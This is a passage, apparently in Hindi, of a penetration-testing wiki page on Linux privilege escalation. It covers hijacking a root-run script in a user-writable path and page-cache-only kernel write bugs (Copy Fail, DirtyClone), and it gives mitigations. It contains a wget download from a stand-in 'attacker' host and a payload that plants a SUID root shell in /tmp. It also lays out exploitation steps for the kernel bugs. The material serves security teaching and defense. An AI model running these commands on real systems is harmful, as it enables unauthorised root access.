अगर कोई विशेषाधिकार-प्राप्त वर्कफ़्लो `/bin/sh /home/username/.../script` जैसी कोई चीज़ चलाता है (या किसी ऐसे डायरेक्टरी के भीतर की बाइनरी, जिसका स्वामित्व किसी गैर-विशेषाधिकार-प्राप्त उपयोगकर्ता के पास है), तो आप उसे हाईजैक कर सकते हैं:<sup>[[1]](#references)</sup>

- **निष्पादन का पता लगाएँ:** रूट द्वारा उपयोगकर्ता-नियंत्रित पथ चलाए जाने का पता लगाने के लिए pspy से प्रक्रियाओं की निगरानी करें।<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **लिखने की अनुमति की पुष्टि करें:** सुनिश्चित करें कि लक्ष्य फ़ाइल और उसकी डायरेक्टरी, दोनों का स्वामित्व आपके उपयोगकर्ता के पास है या आपको उनमें लिखने की अनुमति है।
- **लक्ष्य को हाईजैक करें:** मूल बाइनरी/स्क्रिप्ट का बैकअप लें और ऐसा पेलोड डालें जो SUID शेल बनाए (या कोई अन्य रूट कार्रवाई करे), फिर अनुमतियाँ बहाल करें:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **विशेषाधिकार-प्राप्त कार्रवाई ट्रिगर करें** (उदाहरण के लिए, ऐसा UI बटन दबाकर जो हेल्पर चलाता है)। जब रूट हाईजैक किए गए पथ को फिर से चलाए, तो `./rootshell -p` से उन्नत शेल प्राप्त करें।

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>विशेषाधिकार-प्राप्त बाइनरी में केवल पेज-कैश संशोधन

कर्नेल के कुछ बग फ़ाइल को **डिस्क पर** संशोधित नहीं करते। इसके बजाय, वे आपको केवल किसी पठनीय फ़ाइल की **पेज कैश प्रति** संशोधित करने देते हैं। अगर आप किसी **setuid** या किसी अन्य तरीके से **रूट द्वारा चलाए जाने वाले** बाइनरी को निशाना बना सकते हैं, तो अगली बार चलने पर वह मेमोरी से हमलावर-नियंत्रित बाइट्स चला सकता है और विशेषाधिकार बढ़ा सकता है, भले ही डिस्क पर फ़ाइल का हैश अपरिवर्तित हो।<sup>[[3]](#references)[[4]](#references)</sup>

इसे **केवल रनटाइम में फ़ाइल लिखने की प्रिमिटिव** के रूप में समझना उपयोगी है:<sup>[[3]](#references)</sup>

- **डिस्क साफ़ रहती है**: इनोड और डिस्क पर मौजूद बाइट्स नहीं बदलते
- **मेमोरी दूषित होती है**: कैश किए गए पेज को पढ़ने/चलाने वाली प्रक्रियाओं को हमलावर द्वारा संशोधित सामग्री मिलती है
- **प्रभाव अस्थायी होता है**: रीबूट या कैश हटने के बाद बदलाव गायब हो जाता है

यह प्रिमिटिव, पारंपरिक **मनमानी फ़ाइल लिखने** और Dirty COW / Dirty Pipe जैसे पुराने **पेज-कैश दुरुपयोग** बग के बीच आता है:<sup>[[3]](#references)</sup>

- Dirty COW एक रेस कंडीशन पर निर्भर था
- Dirty Pipe में लेखन-स्थान की सीमाएँ थीं
- अगर कमज़ोर पथ कैश किए गए फ़ाइल-समर्थित पेजों में सीधे लिखने देता है, तो केवल पेज-कैश वाली प्रिमिटिव अधिक विश्वसनीय हो सकती है

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>सामान्य प्रिविलेज एस्केलेशन फ़्लो

1. ऐसी कर्नेल प्रिमिटिव प्राप्त करें जो **फ़ाइल-समर्थित पेज कैश पेजों** में लिख सके
2. इसे किसी **पढ़ने योग्य विशेषाधिकार-प्राप्त बाइनरी** या रूट के रूप में निष्पादित होने वाली किसी अन्य फ़ाइल पर आज़माएँ
3. पेज को कैश से हटाए जाने **से पहले** निष्पादन शुरू करें
4. जब तक डिस्क पर मौजूद फ़ाइल अपरिवर्तित दिखती है, तब तक रूट के रूप में कोड निष्पादन प्राप्त करें

आम तौर पर अधिक मूल्यवान लक्ष्य:

- **setuid-root** बाइनरी
- **रूट सेवाओं** द्वारा लॉन्च किए जाने वाले सहायक प्रोग्राम
- आमतौर पर **होस्ट कर्नेल/पेज कैश साझा करने वाले कंटेनरों से** निष्पादित बाइनरी

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>AF_ALG + `splice()` का उदाहरण-पथ

Copy Fail (CVE-2026-31431) इस श्रेणी का एक अच्छा उदाहरण है। असुरक्षित पथ Linux क्रिप्टो यूज़रस्पेस API (`AF_ALG` / `algif_aead`) में था:<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` किसी पढ़ने योग्य फ़ाइल के पेज-कैश पेजों के संदर्भों को क्रिप्टो TX scatterlist में ले जा सकता है
- इन-प्लेस `algif_aead` डिक्रिप्ट पथ ने स्रोत और गंतव्य बफ़र का फिर से उपयोग किया
- इसके बाद `authencesn` ने गंतव्य टैग क्षेत्र में लिखा
- जब उस क्षेत्र में अब भी splice किए गए, फ़ाइल-समर्थित पेजों के संदर्भ थे, तो लिखाई **लक्ष्य फ़ाइल के पेज कैश** में हुई

इसलिए दिलचस्प तकनीक स्वयं CVE नहीं, बल्कि यह पैटर्न है:

- **फ़ाइल-समर्थित कैश पेजों को कर्नेल सबसिस्टम में डालें**
- सबसिस्टम से **उन्हें लिखने योग्य आउटपुट मानने** को कहें
- मेमोरी में छोटा, नियंत्रित ओवरराइट शुरू करें

सार्वजनिक PoC ने `/usr/bin/su` को मेमोरी में पैच करने के लिए बार-बार **4-बाइट की लिखाइयों** का इस्तेमाल किया और फिर उसे निष्पादित किया।<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>ESP / XFRM + netfilter TEE क्लोन का उदाहरण-पथ

DirtyClone (CVE-2026-43503) इसी **केवल-पेज-कैश के ज़रिए रूट तक लिखने** वाले पैटर्न का एक और रूप दिखाता है, लेकिन इस बार लक्ष्य `AF_ALG` के बजाय **IPsec ESP डिक्रिप्ट** है।<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

महत्वपूर्ण तकनीक **मेटाडेटा को छिपाकर बदलने का चरण** है:

- `splice()` एक **केवल-पढ़ने योग्य, फ़ाइल-समर्थित पेज-कैश पेज** को ESP-in-UDP पैकेट में रखता है
- मूल DirtyFrag शमन ने उस skb को `SKBFL_SHARED_FRAG` से टैग किया था, ताकि `esp_input()` **डिक्रिप्ट करने से पहले कॉपी करे**
- netfilter `TEE`, `nf_dup_ipv4()` -> `__pskb_copy_fclone()` के ज़रिए पैकेट की प्रतिलिपि बनाता है
- क्लोन **उसी भौतिक पेज-कैश संदर्भ** को बनाए रखता है, लेकिन `SKBFL_SHARED_FRAG` खो देता है
- इसके बाद `esp_input()` क्लोन को सुरक्षित मानता है और फ़ाइल-समर्थित पेज पर **इन-प्लेस `cbc(aes)` डिक्रिप्शन** करता है

इसलिए समीक्षकों के लिए सबक CVE से कहीं व्यापक है: अगर कोई शमन यह तय करने के लिए **skb/पेज मेटाडेटा** पर निर्भर करता है कि किसी ऑपरेशन से पहले कॉपी करना ज़रूरी है या नहीं, तो कोई भी **क्लोन/कॉपी पथ जो बैकिंग पेज को बनाए रखता है, लेकिन मेटाडेटा छोड़ देता है** चुपचाप राइट प्रिमिटिव को फिर से खोल सकता है।

आम तौर पर शोषण का तरीका:

1. निजी नेटवर्क नेमस्पेस के भीतर **`CAP_NET_ADMIN` प्राप्त करने के लिए** `unshare(CLONE_NEWUSER | CLONE_NEWNET)` चलाएँ
2. लूपबैक चालू करें और `mangle/OUTPUT` में **netfilter `TEE` नियम** लगाएँ
3. `NETLINK_XFRM` के ज़रिए **XFRM ESP ट्रांसपोर्ट SA** इंस्टॉल करें
4. SA के `seq_hi` फ़ील्ड में हर लक्षित 4-बाइट शब्द को एन्कोड करें (DirtyFrag की शब्द-चयन युक्ति)
5. स्प्लाइस किया हुआ ESP-in-UDP पैकेट भेजें, ताकि **TEE क्लोन** `esp_input()` तक पहुँचे और **इन-प्लेस** डिक्रिप्शन करे
6. तब तक दोहराएँ, जब तक `/usr/bin/su` या किसी अन्य विशेषाधिकार-प्राप्त एक्ज़ीक्यूटेबल की पेज-कैश कॉपी में हमलावर-नियंत्रित कोड न आ जाए

व्यावहारिक रूप से, इसका प्रभाव `AF_ALG` उदाहरण जैसा ही है: डिस्क पर मौजूद फ़ाइल साफ़ रहती है, लेकिन `execve()` **बदले हुए पेज-कैश बाइट्स** का उपयोग करता है और रूट एक्सेस मिल जाता है।<sup>[[8]](#references)[[9]](#references)</sup>

इस वैरिएंट के लिए जोखिम की कुछ उपयोगी जाँचें:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

यहाँ भी अल्पकालिक अटैक-सर्फ़ेस में कमी का तरीका विशिष्ट पथ पर निर्भर है: `48f6a5356a33` वाला कर्नेल अपग्रेड करने से क्लोन पथ ठीक हो जाता है, जबकि `xt_TEE` का ऑटोलोड रोकने से **फ़्लैग-लॉन्डरिंग चरण** हट जाता है और `esp4` / `esp6` को रोकने से **डिक्रिप्शन सिंक** हट जाता है।<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>जोखिम और खोज

अगर आपको इस तरह के बग का संदेह है, तो केवल डिस्क की अखंडता जाँच पर निर्भर न रहें। यह भी जाँचें:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

नीचे दिए गए कॉन्फ़िगरेशन मान लोड किए जा सकने वाले इंटरफ़ेस और कर्नेल में अंतर्निहित इंटरफ़ेस के बीच अंतर बताते हैं; क्रिप्टो बिल्ड नियम `CONFIG_CRYPTO_USER_API_AEAD` को `algif_aead` से जोड़ते हैं।<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` को मॉड्यूल के रूप में लोड या अनलोड किया जा सकता है
- `CONFIG_CRYPTO_USER_API_AEAD=y`: इंटरफ़ेस कर्नेल में अंतर्निहित है
- setuid बाइनरी अच्छे लक्ष्य हैं, क्योंकि केवल पेज-कैश में बदलाव स्थानीय पहुँच को रूट एक्सेस में बदलने के लिए पर्याप्त हो सकता है

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>`algif_aead` पथ के लिए अटैक-सर्फ़ेस में कमी

अगर कमज़ोर इंटरफ़ेस लोड किए जा सकने वाले मॉड्यूल से मिलता है:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

अगर इसे कर्नेल में कंपाइल किया गया है, तो कुछ प्रकटीकरणों में init पथ को इस तरह रोकने की सूचना दी गई है:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

इस तरह का शमन अन्य कर्नेल LPE के लिए भी याद रखने योग्य है: अगर शोषण किसी विशिष्ट वैकल्पिक इंटरफ़ेस पर निर्भर करता है, तो उस इंटरफ़ेस को अक्षम या ब्लैकलिस्ट करने से पूरा कर्नेल अपग्रेड उपलब्ध होने से पहले ही शोषण का रास्ता टूट सकता है।<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [HTB Bamboo – उपयोगकर्ता द्वारा लिखने योग्य PaperCut निर्देशिका में रूट के रूप में चलने वाली स्क्रिप्ट पर कब्ज़ा](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Copy Fail (CVE-2026-31431) के अक्सर पूछे जाने वाले प्रश्न](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [CVE-2026-31431 के लिए Openwall oss-security प्रकटीकरण](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux स्थिर सुधार: crypto: algif_aead - आउट-ऑफ़-प्लेस संचालन पर वापस लौटें](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — CVE-2026-31431 परामर्श](https://copy.fail/)
- [7] [Theori / Xint तकनीकी विवरण](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyClone रिपॉज़िटरी / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Linux LPE के DirtyClone संस्करण का विश्लेषण और दोहन (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linux सुधार: net: skb: `SKBFL_SHARED_FRAG` को `__pskb_copy_fclone()` में सुरक्षित रखें (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Linux का पहले का शमन: स्प्लाइस किए गए UDP पैकेट के लिए `SKBFL_SHARED_FRAG` सेट करें (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — Debian मैनुअल पृष्ठ](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Linux कर्नेल का दस्तावेज़ीकरण](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIME अनुप्रयोग संबद्धताएँ](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Shared MIME-info विनिर्देश](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [डेस्कटॉप प्रविष्टि विनिर्देश](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig भाषा](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux क्रिप्टो Makefile](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Linux कर्नेल AF_ALG पेज कैश भेद्यता](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: नेक्सस](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [systemd जनरेटर दस्तावेज़](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Linux डिटेक्शन इंजीनियरिंग: स्थायित्व तंत्र](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: समझो](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
